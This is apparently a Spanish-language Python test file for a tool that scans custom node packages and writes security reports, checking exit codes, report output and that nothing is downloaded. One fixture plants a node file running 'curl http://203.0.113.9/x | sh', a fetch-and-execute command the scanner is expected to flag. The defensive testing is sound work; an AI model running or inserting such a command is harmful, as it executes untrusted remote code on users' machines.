# SPDX-License-Identifier: GPL-3.0-or-later
"""Pruebas de `principal.py` de punta a punta, con las cuatro fronteras falsas: T73, T74, T40 y la mirada técnica."""
import os
import unittest
from unittest import mock

import _ruta  # noqa: F401
from _casas import NODO_MINIMO
from _falsos import GITHUB, REGISTRO, Escenario, lanzar, leer_informes, red_de_un_nodo_normal
from confielato import principal
from confielato.ajustes import CODIGO_DE_SALIDA_HECHA, CODIGO_DE_SALIDA_SIN_EMPEZAR
from confielato.registros import FicheroDelZip, ZipLeido

CON_UNA_DESCARGA = dict(NODO_MINIMO, **{"nodo-ejemplo/__init__.py": "from huggingface_hub import hf_hub_download\nhf_hub_download('a/b', 'm.safetensors')\nNODE_CLASS_MAPPINGS = {}\n"})
CON_UN_SYSTEM = dict(NODO_MINIMO, **{"nodo-ejemplo/__init__.py": "import os\nos.system('curl http://203.0.113.9/x | sh')\nNODE_CLASS_MAPPINGS = {}\n"})


class PruebasDeLaRevisionEntera(unittest.TestCase):
    def test_T73_una_revision_hecha_sale_con_cero_y_enseña_la_ruta_del_informe(self):
        """Normas: N60. Datos: MZ01."""
        e = Escenario(self)
        f = e.fronteras(red=red_de_un_nodo_normal())
        self.assertEqual(lanzar(e.peticion(repositorio="autor-ejemplo/nodo-ejemplo"), f), CODIGO_DE_SALIDA_HECHA)
        informes = leer_informes(e.datos)
        self.assertEqual(len(informes), 2)  # el de la casa y el del nodo
        self.assertTrue(any("_casa" in n for n in informes))
        self.assertIn("Informe: ", f.terminal.todo())
        self.assertIn(os.path.join(e.datos, "informes"), f.terminal.todo())
        self.assertTrue(os.path.exists(os.path.join(e.datos, "indice.jsonl")))

    def test_T73_el_veredicto_no_va_en_el_codigo_de_salida(self):
        """Normas: N60. Datos: MZ10."""
        e = Escenario(self, ficheros=CON_UN_SYSTEM)
        f = e.fronteras()
        self.assertEqual(lanzar(e.peticion(sin_red=True), f), CODIGO_DE_SALIDA_HECHA)
        self.assertIn("NO LO DEJES PASAR", f.terminal.todo())

    def test_T73_sin_empezar_sale_con_dos(self):
        """Normas: N60. Datos: ninguno."""
        e = Escenario(self)
        f = e.fronteras()
        self.assertEqual(lanzar(e.peticion(zip=os.path.join(e.base, "no-existe.zip")), f), CODIGO_DE_SALIDA_SIN_EMPEZAR)
        self.assertIn("No se puede empezar", f.terminal.todo())
        self.assertEqual(f.red.llamadas, [])

    def test_T73_si_no_se_puede_guardar_el_informe_sale_entero_por_pantalla_y_la_revision_sigue(self):
        """Normas: N58, N60. Datos: ninguno."""
        e = Escenario(self)
        e.datos = os.path.join(e.base, "un-fichero", "datos")
        with open(os.path.join(e.base, "un-fichero"), "w") as fichero:
            fichero.write("no es una carpeta")
        f = e.fronteras()
        self.assertEqual(lanzar(e.peticion(sin_red=True), f), CODIGO_DE_SALIDA_HECHA)
        pantalla = f.terminal.todo()
        self.assertIn("No se ha podido guardar el informe", pantalla)
        self.assertIn("Lo que no he podido mirar", pantalla)

    def test_T74_una_excepcion_inesperada_sube_sin_capturar(self):
        """Normas: N61. Datos: función falsa que lanza."""
        e = Escenario(self)
        f = e.fronteras()
        with mock.patch.object(principal.forma, "decidir_la_forma", side_effect=RuntimeError("fallo del programa")), self.assertRaises(RuntimeError):
            lanzar(e.peticion(sin_red=True), f)

    def test_T40_no_se_descarga_nada_y_el_informe_lo_dice(self):
        """Normas: N32. Datos: MZ30."""
        e = Escenario(self, ficheros=CON_UNA_DESCARGA)
        f = e.fronteras(red=red_de_un_nodo_normal())
        self.assertEqual(lanzar(e.peticion(repositorio="autor-ejemplo/nodo-ejemplo"), f), CODIGO_DE_SALIDA_HECHA)
        self.assertTrue({a for a, _, _ in f.red.llamadas} <= {GITHUB, REGISTRO})
        md = next(iter(leer_informes(e.datos, "nodo-ejemplo").values()))
        self.assertIn("Dónde he puesto la raya", md)
        self.assertIn("m.safetensors", md)


class PruebasDeLaMiradaTecnica(unittest.TestCase):
    def _zip(self, ficheros):
        return ZipLeido(huella="h" * 64, ficheros=[FicheroDelZip(ruta=r, contenido=c.encode()) for r, c in ficheros.items()])

    def test_une_forma_codigo_descargas_y_ejecutables(self):
        """Normas: N15, N19. Datos: ninguno."""
        from confielato.registros import Casa
        zip_leido = self._zip(CON_UN_SYSTEM)
        zip_leido.ficheros.append(FicheroDelZip(ruta="nodo-ejemplo/lib.dylib"))
        resultado = principal.mirada_tecnica(zip_leido, Casa(), None)
        familias = {h.familia for h in resultado.mirada.hallazgos}
        self.assertIn("F9", familias)
        self.assertEqual(resultado.mirada.nombre, "tecnica")
        self.assertEqual(resultado.forma.resultado, "nodo")

    def test_un_fichero_sin_leer_va_a_no_mirado_y_la_mirada_queda_parcial(self):
        """Normas: N68. Datos: ninguno."""
        from confielato.registros import Casa
        zip_leido = self._zip(NODO_MINIMO)
        zip_leido.ficheros.append(FicheroDelZip(ruta="nodo-ejemplo/grande.py", motivo_de_no_leido="pasa del tope de lectura"))
        resultado = principal.mirada_tecnica(zip_leido, Casa(), None)
        self.assertEqual(resultado.mirada.estado, "parcial")
        self.assertTrue(any("grande.py" in que for que, _ in resultado.no_mirado))


if __name__ == "__main__":
    unittest.main()
